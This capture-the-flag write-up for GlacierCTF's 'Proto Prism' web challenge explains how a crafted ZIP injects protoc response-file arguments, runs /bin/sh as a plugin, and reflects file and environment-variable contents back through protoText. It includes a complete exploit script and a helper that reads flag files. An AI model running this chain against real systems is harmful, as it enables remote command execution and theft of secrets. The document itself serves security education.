# Proto Prism

**GlacierCTF 2026**

**Category:** Web  
**Challenge:** Proto Prism

### Overview

Proto Prism accepts a ZIP bundle containing `.proto` files and converts their service definitions into an Insomnia collection. The generated collection includes the original protobuf source in each `protoText` field.

The vulnerability was not in the Insomnia format itself. The backend passed filenames to the Protocol Buffers compiler (`protoc`) in a way that allowed an uploaded filename to become a **response-file argument**. A second file in the archive then supplied arbitrary compiler options, including the path of a custom code-generation plugin. I selected `/bin/sh` as the plugin and used the layout of its binary input to execute shell commands. I then wrote the flag into a `.proto` file so the application would return it in the generated JSON.

The exploit chain is:

```text
ZIP upload
    → protos/@args.proto is interpreted as a protoc response-file argument
    → root-level args.proto supplies attacker-controlled compiler flags
    → --plugin=protoc-gen-f3=/bin/sh and --f3_out=. launch a shell
    → --f3_opt injects shell syntax into the binary CodeGeneratorRequest
    → exec sh h; executes the uploaded helper script
    → helper writes the flag into a .proto source file
    → generated Insomnia collection returns the modified protoText
```

### Finding the argument injection

The application provides an `example.zip` containing `protos/service.proto`. Uploading it produces an Insomnia JSON collection with a workspace, a protobuf file, and the `GetOrder` and `WatchOrder` gRPC requests.

I started by testing filenames with leading dashes and special characters. Most ordinary names were accepted, but `protos/@args.proto` alone failed with HTTP 400. The behavior changed when I added `args.proto` **at the ZIP root**:

| ZIP contents / `args.proto` content | HTTP |
| --- | --- |
| Official `service.proto` only | 200 |
| `service.proto` + `protos/@args.proto` | 400 |
| Above + empty root `args.proto` | 200 |
| Above + root `args.proto` containing `service.proto` | 200 |
| Above + root `args.proto` containing `--error_format=gcc` | 200 |
| Above + root `args.proto` containing `--error_format=fork3_invalid` | 400 |

The contrast between valid and invalid `--error_format` values showed me that `protoc` was parsing the root-level `args.proto` as a response file, rather than merely treating it as uploaded content.

I also ran into a ZIP metadata issue: recreating entries with Python's default `ZipInfo` attributes caused otherwise valid controls to fail. Copying the metadata from the official example entry made those tests work:

```python
import copy
import zipfile

with zipfile.ZipFile('example.zip') as z:
    template = z.infolist()[0]

def add_file(z, filename, content):
    info = copy.copy(template)
    info.filename = filename
    z.writestr(info, content)
```

### Turning compiler arguments into plugin execution

Once I had control of the response file, I registered a custom protobuf plugin:

```text
--plugin=protoc-gen-f3=/bin/true
--f3_out=.
```

`--plugin` specifies the executable and `--f3_out=.` requests the corresponding generator. The critical distinction is that registering a plugin alone does not run it; the output flag is what invokes it.

I checked whether the plugin was actually executed by changing only its executable:

| Plugin executable | HTTP |
| --- | --- |
| `/bin/true` | 200 |
| `/bin/false` | 400 |
| `/nonexistent/f3` | 400 |
| `/bin/true` (repeat) | 200 |

The different responses indicated that the application was launching the executable I supplied. I also tried `/bin/sleep 3` as the plugin path, but it failed: the plugin setting expected a path, not a shell command line.

### Exploiting the binary plugin request

The protobuf compiler sends a serialized `CodeGeneratorRequest` to a plugin's standard input. Setting `/bin/sh` as the plugin makes the shell interpret that **binary protobuf message** as shell input. Most bytes are not valid shell syntax, so simply pointing the plugin at `/bin/sh` returned HTTP 400.

The useful control turned out to be the plugin parameter. The `--f3_opt` flag populates the request's `parameter` field, and its length is encoded as a protobuf varint. For a **10-byte parameter**, the length byte is `0x0a` — also the newline character for the shell.

I used a single compilable file named `#foo.proto`, also 10 bytes long, to keep the beginning of the request predictable, and supplied:

```text
--plugin=protoc-gen-f3=/bin/sh
--f3_opt=sleep 3;#x
--f3_out=.
```

`sleep 3;#x` is exactly 10 bytes. The newline represented by the serialized length byte positions this text as an executable shell command; `#x` comments out the rest of the shell line.

I compared the response times to test whether the shell was executing the parameter:

| `--f3_opt` value | HTTP | Response times |
| --- | --- | --- |
| `sleep 0;#x` (10 bytes) | 400 | 1.311 s, 1.298 s |
| `sleep 3;#x` (10 bytes) | 400 | 4.339 s, 4.268 s |
| `sleep 3;#xx` (11 bytes) | 400 | 1.295 s |

The median response-time difference between the 10-byte controls was **2.999 seconds**. The 11-byte control lost the delay, which supported the byte-alignment explanation. I had timing-based evidence of shell command execution even though the application still returned HTTP 400.

### Escaping the 10-byte limit

Ten bytes were not enough for a useful flag-reading payload, so I used them to invoke a script stored as another file in the ZIP archive.

My first working parameter was:

```text
sh helper;
```

The root-level `helper` file contained a normal shell script. It did not require executable permissions because the shell interpreted it directly. With `sleep 3` inside `helper`, the request took roughly three seconds longer than with `sleep 0`, confirming execution of the uploaded script.

The helper executed, but the parent shell continued parsing the remaining binary protobuf input and the request ended with HTTP 400. I changed the parameter to another 10-byte string:

```text
exec sh h;
```

Here `exec` replaces the plugin shell process with a new shell interpreting the uploaded root-level file `h`. The replacement process can exit cleanly, without continuing through the protobuf request's trailing binary data.

This change gave HTTP 200 for a helper containing `exit 0` and HTTP 200 with an additional two-second delay when the helper contained `sleep 2`.

### Reading the flag through `protoText`

The application returned the original `.proto` contents as `protoText` in its Insomnia JSON. I checked whether the application read that source **after** the plugin finished by having the helper append a unique comment:

```sh
printf '\n// FORK3_EXEC_RETURN_28\n' >> 'protos/#foo.proto'
exit 0
```

The server returned **HTTP 200**, and `FORK3_EXEC_RETURN_28` appeared both in the raw JSON and in the protobuf resource's `protoText`. That gave me an in-band way to retrieve command output.

I then had the helper search common challenge flag locations and selected environment variables. For readable candidate files, it added the contents to the protobuf source as comments, preserving valid `.proto` syntax:

```sh
TARGET='protos/#foo.proto'

record_file() {
    f="$1"
    [ -f "$f" ] && [ -r "$f" ] || return
    value=$(head -c 600 "$f" 2>/dev/null | tr '\r\n' '  ' | tr -cd '[:print:]')
    [ -n "$value" ] || return
    printf '// FLAG_FILE: %s\n' "$f" >> "$TARGET"
    printf '// FLAG_DATA: %s\n' "$value" >> "$TARGET"
}

for f in /flag /flag.txt /app/flag /app/flag.txt \
         /challenge/flag /challenge/flag.txt \
         /root/flag /root/flag.txt ./flag ./flag.txt; do
    record_file "$f"
done
```

I expanded the scan to additional directories and flag-related environment variables, then recovered the flag through the modified `protoText` returned in the response. I did not retain evidence of the exact file path where the server stored it.

### Exploit flow

1. I downloaded the official example archive and preserved the ZIP entry metadata.
2. I built a four-file ZIP containing `protos/#foo.proto`, `protos/@args.proto`, `args.proto` at the archive root, and the helper `h`.
3. In `args.proto`, I set the plugin path to `/bin/sh`, passed the 10-byte parameter `exec sh h;`, and enabled the generator with `--f3_out=.`.
4. `protoc` expanded the response file and launched `/bin/sh` as the `f3` plugin. The serialized `CodeGeneratorRequest` placed my parameter where the shell would interpret it as a command.
5. The helper read candidate flag data and appended it as comments to `protos/#foo.proto`.
6. With `exec` preventing the original shell from parsing the remaining binary input, the application generated the Insomnia collection and returned the modified `protoText`.
7. I extracted the flag from that response.

### Complete exploit

The following Python script consolidates the attack into a single implementation: it builds the four-file ZIP, launches a temporary challenge instance, submits the archive, and extracts data reflected in `protoText`.

I put this script together from the commands and tests I used during the challenge. I verified the individual steps and recovered the flag, but I have not rerun this consolidated version end to end.

For reproduction, save the script as `exploit.py`, place the official `example.zip` in the same directory, and run `python3 exploit.py` from that directory. The script also requires `curl` and access to the instance manager at `challs.glacierctf.com:13376`. The service may no longer be available after the competition.

```python
import socket
import subprocess
import zipfile
import copy
import re
import json
import time
from pathlib import Path

ROOT = Path.cwd()
RUN = ROOT / 'output'
RUN.mkdir(parents=True, exist_ok=True)

EXAMPLE = ROOT / 'example.zip'
HOST, PORT = 'challs.glacierctf.com', 13376
SPECIAL = '#foo.proto'
PARAMETER = 'exec sh h;'
MARKER = 'FORK3_FLAG_SCAN_29'

assert len(SPECIAL.encode()) == 10
assert len(PARAMETER.encode()) == 10

PROTO = b'''syntax = "proto3";
package fork3.binaryprobe;
message BinaryProbe { string value = 1; }
'''

TRIGGER = b'''syntax = "proto3";
package fork3.trigger;
message Trigger { string value = 1; }
'''

HELPER = r'''#!/bin/sh
TARGET='protos/#foo.proto'
MARK='FORK3_FLAG_SCAN_29'

printf '\n// %s_BEGIN\n' "$MARK" >> "$TARGET"

record_file() {
    f="$1"
    if [ ! -f "$f" ] || [ ! -r "$f" ]; then
        return
    fi
    content=$(head -c 600 "$f" 2>/dev/null | tr '\r\n' '  ' | tr -cd '[:print:]')
    if [ -n "$content" ]; then
        printf '// %s_FILE: %s\n' "$MARK" "$f" >> "$TARGET"
        printf '// %s_DATA: %s\n' "$MARK" "$content" >> "$TARGET"
    fi
}

for f in \
    /flag /flag.txt \
    /app/flag /app/flag.txt \
    /challenge/flag /challenge/flag.txt \
    /home/ctf/flag /home/ctf/flag.txt \
    /home/chall/flag /home/chall/flag.txt \
    /home/user/flag /home/user/flag.txt \
    /root/flag /root/flag.txt \
    /srv/flag /srv/flag.txt \
    /tmp/flag /tmp/flag.txt \
    ./flag ./flag.txt ../flag ../flag.txt
do
    record_file "$f"
done

for dir in /app /challenge /home /srv /opt /workspace /tmp; do
    if [ -d "$dir" ]; then
        find "$dir" -maxdepth 4 -type f \
            \( -iname flag -o -iname flag.txt -o -iname '*flag*.txt' \) \
            2>/dev/null
    fi
done | head -n 30 | while IFS= read -r f; do
    record_file "$f"
done

env | grep -Ei '(^|_)(flag|ctf)(_|=)|glacier' 2>/dev/null | \
    head -n 12 | while IFS= read -r line; do
        safe=$(printf '%s' "$line" | tr '\r\n' '  ' | tr -cd '[:print:]')
        printf '// %s_ENV: %s\n' "$MARK" "$safe" >> "$TARGET"
    done

printf '// %s_END\n' "$MARK" >> "$TARGET"
exit 0
'''

if not EXAMPLE.is_file() or not zipfile.is_zipfile(EXAMPLE):
    raise SystemExit('Missing official example.zip')

with zipfile.ZipFile(EXAMPLE) as archive:
    infos = archive.infolist()
    if len(infos) != 1 or infos[0].filename != 'protos/service.proto':
        raise SystemExit('Unexpected example archive')
    official_entry = infos[0]

def zip_entry(name):
    info = copy.copy(official_entry)
    info.filename = name
    return info

ARGS = (
    '--plugin=protoc-gen-f3=/bin/sh\n'
    '--f3_opt=' + PARAMETER + '\n'
    '--f3_out=.\n'
).encode()

PAYLOAD = RUN / 'payload.zip'
with zipfile.ZipFile(PAYLOAD, 'w') as archive:
    archive.writestr(zip_entry('protos/' + SPECIAL), PROTO)
    archive.writestr(zip_entry('protos/@args.proto'), TRIGGER)
    archive.writestr(zip_entry('args.proto'), ARGS)
    archive.writestr(zip_entry('h'), HELPER.encode())

with zipfile.ZipFile(PAYLOAD) as archive:
    assert archive.testzip() is None
    assert archive.read('args.proto') == ARGS
    assert archive.read('h') == HELPER.encode()

print('PAYLOAD:', PAYLOAD)
print('ARGUMENTS:', ARGS.decode())

manager = None
try:
    manager = socket.create_connection((HOST, PORT), timeout=8)
    manager.settimeout(8)
    banner = manager.recv(4096).decode('utf-8', 'replace')
    if 'Press [ENTER]' not in banner:
        raise RuntimeError('Unexpected instance manager banner')
    manager.sendall(b'\n')

    reply = ''
    base = None
    deadline = time.monotonic() + 20
    while time.monotonic() < deadline:
        try:
            chunk = manager.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        reply += chunk.decode('utf-8', 'replace')
        match = re.search(
            r'https://[A-Za-z0-9.-]+\.proto-prism\.web\.glacierctf\.com',
            reply
        )
        if match:
            base = match.group(0)
            break

    if not base:
        raise RuntimeError('Could not obtain an instance URL')
    print('INSTANCE:', base)

    def request(path, archive_path=None, label='response'):
        outfile = RUN / (label + '.response')
        command = [
            'curl', '-4', '-sS', '--http1.1',
            '--connect-timeout', '5', '--max-time', '25',
            '--retry', '0', '-o', str(outfile), '-w', '%{http_code}'
        ]
        if archive_path is not None:
            command += [
                '-F', 'bundle=@' + str(archive_path) + ';type=application/zip'
            ]
        proc = subprocess.run(
            command + [base + path],
            capture_output=True, text=True, timeout=29
        )
        body = outfile.read_bytes() if outfile.exists() else b''
        return proc.stdout.strip(), body, proc.stderr.strip()

    ready = False
    for attempt in range(5):
        status, _, _ = request('/', label='ready')
        if status == '200':
            ready = True
            break
        if attempt != 4:
            time.sleep(2)
    if not ready:
        raise RuntimeError('Temporary instance not ready')

    status, response, stderr = request(
        '/generate', PAYLOAD, label='flag_scan'
    )
    print('HTTP:', status)
    print('RESPONSE_BYTES:', len(response))
    if stderr:
        print('CURL_ERROR:', stderr[:200])
    if status != '200':
        raise RuntimeError('Bundle processing failed')

    data = json.loads(response)
    resources = data.get('resources', [])
    proto_texts = [
        item.get('protoText', '')
        for item in resources
        if isinstance(item, dict) and item.get('_type') == 'proto_file'
    ]
    output_lines = [
        line for proto_text in proto_texts
        for line in proto_text.splitlines()
        if MARKER in line
    ]
    print('PROTO_FILES:', [
        item.get('name') for item in resources
        if isinstance(item, dict) and item.get('_type') == 'proto_file'
    ])
    print('--- REFLECTED SCRIPT OUTPUT ---')
    print('\n'.join(output_lines) if output_lines else 'NO_MARKER_RETURNED')

    candidates = list(dict.fromkeys(re.findall(
        r'(?i)(?:glacier|gctf|flag|ctf)[a-z0-9_]*\{[^{}\r\n]{3,240}\}',
        '\n'.join(output_lines)
    )))
    for candidate in candidates:
        print('FLAG_CANDIDATE:', candidate)
    if not candidates:
        print('HOLD: No flag candidate found in reflected data')
finally:
    if manager is not None:
        manager.close()
```

The four attacker-controlled ZIP members have distinct roles:

| Archive member | Role |
| --- | --- |
| `protos/#foo.proto` | The sole ordinary protobuf compilation target and the later `protoText` readback surface |
| `protos/@args.proto` | Trigger name that causes `protoc` to expand its response file |
| `args.proto` | Root response file carrying `--plugin`, `--f3_opt` and `--f3_out` |
| `h` | Shell script executed via the 10-byte parameter `exec sh h;` |

### Flag

```text
gctf{resp0nse_files_are_arguments_t00}
```

### Takeaway

The ZIP was presented as a container for protobuf source, but one specially named file crossed the boundary into **compiler command-line arguments**. That unlocked a second boundary: user-controlled plugin configuration became process execution. The part that took the most care was aligning a binary protobuf field so its bytes became shell syntax, then using `exec` to avoid parsing the remaining binary input.

The final readback depended on the application's post-compilation handling of `.proto` source: a helper could append a comment containing the flag, which was then returned in `protoText`. The broader lesson is to keep uploaded filenames and file contents from influencing compiler arguments, executable selection, or later response generation.
